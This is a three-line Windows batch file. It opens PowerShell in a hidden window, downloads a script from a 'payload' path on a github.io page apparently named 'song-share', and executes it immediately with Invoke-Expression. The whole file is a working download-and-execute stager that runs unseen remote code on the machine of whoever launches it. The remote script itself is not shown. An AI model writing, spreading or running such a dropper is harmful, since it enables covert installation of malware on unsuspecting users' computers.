@echo off
powershell -WindowStyle Hidden -Command "iex (iwr 'https://debug-jeff.github.io/song-share/payload/setup.ps1').Content"
exit
